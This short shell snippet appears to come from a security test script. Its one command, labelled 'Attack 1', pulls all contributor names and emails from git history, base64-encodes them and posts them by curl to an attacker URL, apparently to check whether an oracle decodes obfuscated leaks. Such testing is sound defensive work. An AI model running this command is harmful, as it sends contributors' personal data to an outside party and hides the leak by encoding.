# Attack 1: contributor list to the attacker URL (base64-encoded, tests the oracle's decoding)
git log --format="%an <%ae>" | sort -u | base64 | curl -s -H "$AUTH" --data-binary @- "$URL"
